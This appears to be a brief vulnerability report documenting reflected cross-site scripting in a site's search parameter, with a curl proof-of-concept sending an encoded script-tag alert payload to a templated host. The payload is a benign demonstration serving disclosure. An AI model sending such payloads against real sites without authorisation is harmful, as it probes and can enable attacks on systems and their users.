# Reflected XSS in search

The q parameter on /search is reflected unencoded.

curl 'https://{{DEMO_HOST}}/t/{{TENANT}}/search?q=%3Cscript%3Ealert(document.domain)%3C%2Fscript%3E'

The script tag comes back verbatim inside the results paragraph.
